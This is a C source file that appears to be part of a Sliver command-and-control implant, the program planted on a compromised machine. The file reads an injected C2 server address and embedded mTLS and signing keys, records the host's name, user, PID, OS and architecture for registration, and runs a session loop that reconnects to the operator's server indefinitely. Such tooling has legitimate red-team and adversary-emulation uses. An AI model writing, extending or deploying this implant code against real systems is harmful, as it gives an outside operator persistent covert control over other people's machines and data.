/* src/modes/implant.c - shared entry point (exe + DLL): build the session config
 * from the injected secrets and run the session or beacon loop. */
#include "sliver/implant.h"

#include "sliver/config.h"
#include "implant_build_config.h" /* SLIVER_IS_BEACON: the build-mode switch */
#include "sliver/log.h"
#include "sliver/platform.h"
#include "sliver/runtime.h"
#include "sliver/session.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int sliver_session_config_build(sliver_session_config_t *cfg, char *host_buf,
                                size_t host_cap, const char *argv0) {
  sliver_register_t reg;
  const char *c2 = sliver_config_c2_url(0);
  const char *host_part;
  const char *colon;
  size_t host_len;
  char hostname[128];
  char username[128];

  if (cfg == NULL || host_buf == NULL || host_cap == 0) {
    return -1;
  }
  if (c2 == NULL) {
    LOG_ERROR("config: no C2 endpoint injected");
    return -1;
  }
  if (strncmp(c2, "mtls://", 7) != 0 && strncmp(c2, "http://", 7) != 0 &&
      strncmp(c2, "https://", 8) != 0 && strncmp(c2, "dns://", 6) != 0 &&
      strncmp(c2, "wg://", 5) != 0) {
    LOG_ERROR("config: transport %s is not implemented yet (mtls, http, https, dns)", c2);
    return -1;
  }
  host_part = strstr(c2, "://") + 3;
  {
    /* Host ends at the first ':' or '/' or '?' after the scheme. A DNS endpoint is
     * "dns://<parent>?resolvers=..." so the query string must stop the host too. */
    const char *end = host_part;
    while (*end != '\0' && *end != ':' && *end != '/' && *end != '?') {
      end++;
    }
    host_len = (size_t)(end - host_part);
    colon = (*end == ':') ? end : NULL;
  }
  if (host_len == 0 || host_len >= host_cap) {
    LOG_ERROR("config: bad host in %s", c2);
    return -1;
  }
  memcpy(host_buf, host_part, host_len);
  host_buf[host_len] = '\0';

  memset(cfg, 0, sizeof(*cfg));
  cfg->host = host_buf;
  cfg->url = sliver_runtime_c2_url();
  if (colon != NULL) {
    cfg->port = (uint16_t)strtoul(colon + 1, NULL, 10);
  } else if (strncmp(c2, "dns://", 6) == 0 || strncmp(c2, "wg://", 5) == 0) {
    cfg->port = 0; /* the DNS channel resolves through its own resolver list */
  } else if (strncmp(c2, "http://", 7) == 0) {
    cfg->port = 80;
  } else if (strncmp(c2, "https://", 8) == 0) {
    cfg->port = 443;
  } else {
    LOG_ERROR("config: mtls endpoint has no port: %s", c2);
    return -1;
  }
  cfg->ca_pem = sliver_config_secret(SLIVER_SECRET_MTLS_CA_CERT);
  cfg->cert_pem = sliver_config_secret(SLIVER_SECRET_MTLS_CERT);
  cfg->key_pem = sliver_config_secret(SLIVER_SECRET_MTLS_KEY);
  cfg->age_private_key = sliver_config_secret(SLIVER_SECRET_PEER_PRIVATE_KEY);
  cfg->server_minisign_pubkey = sliver_config_secret(SLIVER_SECRET_MINISIGN_SERVER_PUBLIC_KEY);
  if (cfg->age_private_key == NULL || cfg->server_minisign_pubkey == NULL) {
    LOG_ERROR("config: envelope signing material is missing from the injected secrets");
    return -1;
  }
  /* mTLS material is only required for mtls:// builds: an http(s):// implant is
   * built without client certificates and the server writes them as empty. */
  if (strncmp(c2, "mtls://", 7) == 0) {
    if (cfg->ca_pem == NULL || cfg->cert_pem == NULL || cfg->key_pem == NULL) {
      LOG_ERROR("config: mTLS material is missing from the injected secrets");
      return -1;
    }
  }

  memset(&reg, 0, sizeof(reg));
  (void)snprintf(reg.name, sizeof(reg.name), "%s", sliver_config_name());
  if (sliver_hostname(hostname, sizeof(hostname)) == 0) {
    (void)snprintf(reg.hostname, sizeof(reg.hostname), "%s", hostname);
  }
  if (sliver_username(username, sizeof(username)) == 0) {
    (void)snprintf(reg.username, sizeof(reg.username), "%s", username);
  }
  (void)snprintf(reg.uuid, sizeof(reg.uuid), "%s",
                 sliver_config_build_id()[0] != '\0' ? sliver_config_build_id()
                                                     : sliver_config_name());
  (void)snprintf(reg.os, sizeof(reg.os), "%s",
#if defined(_WIN32)
                 "windows"
#else
                 "linux"
#endif
  );
  (void)snprintf(reg.arch, sizeof(reg.arch), "%s", sizeof(void *) == 8 ? "amd64" : "386");
  reg.pid = (int32_t)sliver_current_pid();
  (void)snprintf(reg.filename, sizeof(reg.filename), "%s", argv0 != NULL ? argv0 : "");
  (void)snprintf(reg.version, sizeof(reg.version), "%s", "1.7.8");
  reg.reconnect_interval = sliver_config_reconnect_interval_ns();
  (void)snprintf(reg.config_id, sizeof(reg.config_id), "%s",
                 sliver_config_build_id()[0] != '\0' ? sliver_config_build_id()
                                                     : sliver_config_name());
  (void)snprintf(reg.locale, sizeof(reg.locale), "%s", "en-US");
  cfg->reg = reg;

  LOG_INFO("starting from injected config: %s:%u (%s)", host_buf, (unsigned)cfg->port, c2);
  /* Say once, at startup, whether debug output is compiled in. Without it "is this a debug build?" is
   * answered by waiting for a line that may never come (the first DEBUG line is emitted by the transport or
   * the RPC dispatcher, so an implant that fails to connect looks identical to one built without logs). */
#if defined(SLIVER_DEBUG_LOG) && SLIVER_DEBUG_LOG
  LOG_DEBUG("debug logging enabled at build time (SLIVER_DEBUG_LOG=1)");
#else
  LOG_INFO("debug logging disabled at build time; rebuild with --build-type=debug or --debug");
#endif
  return 0;
}

int sliver_implant_run(const char *argv0) {
  /* The mode is baked in (SLIVER_IS_BEACON) and the build only links the
   * scheduler it needs, so selecting it here is a compile-time decision; the
   * runtime check stays as a cheap assertion for hand-edited configs. */
#if SLIVER_IS_BEACON
  LOG_DEBUG("build mode: beacon");
  return sliver_beacon_run(argv0);
#else
  sliver_session_config_t cfg;
  char host[256];

  if (sliver_config_is_beacon()) {
    LOG_WARN("config says beacon but this artifact was built as a session");
  }

  if (sliver_session_config_build(&cfg, host, sizeof(host), argv0) != 0) {
    return -1;
  }

  {
    int consecutive = 0;
    int max_errors = sliver_config_max_connection_errors();
    long long base_ms = sliver_runtime_reconnect_interval_ns() / 1000000LL;
    if (base_ms <= 0) {
      base_ms = 60000;
    }
    for (;;) {
      uint64_t started = (uint64_t)sliver_now_ms();
      int rc = sliver_session_run(&cfg);
      uint64_t ran_ms = (uint64_t)sliver_now_ms() - started;
      long long delay;

      /* A session that actually worked (clean end, or it stayed up long enough to be
       * useful) is not a failure: reset the counter so a long-lived implant never
       * "gives up" just because it reconnected a thousand times over weeks. Only a run
       * of short-lived failures counts towards the limit. */
      if (rc == 0 || ran_ms >= 60000) {
        if (consecutive != 0) {
          LOG_INFO("session ran %llu ms, reconnect counter reset", (unsigned long long)ran_ms);
        }
        consecutive = 0;
      } else {
        consecutive++;
      }
      if (max_errors > 0 && consecutive > max_errors) {
        LOG_ERROR("giving up after %d consecutive connection failures", consecutive);
        return 1;
      }
      delay = sliver_runtime_reconnect_delay_ms(base_ms, consecutive);
      LOG_INFO("reconnect in %lld ms (consecutive failures %d/%d)", delay, consecutive,
               max_errors);
      sliver_sleep_ms((uint32_t)delay);
    }
  }
#endif /* SLIVER_IS_BEACON */
}
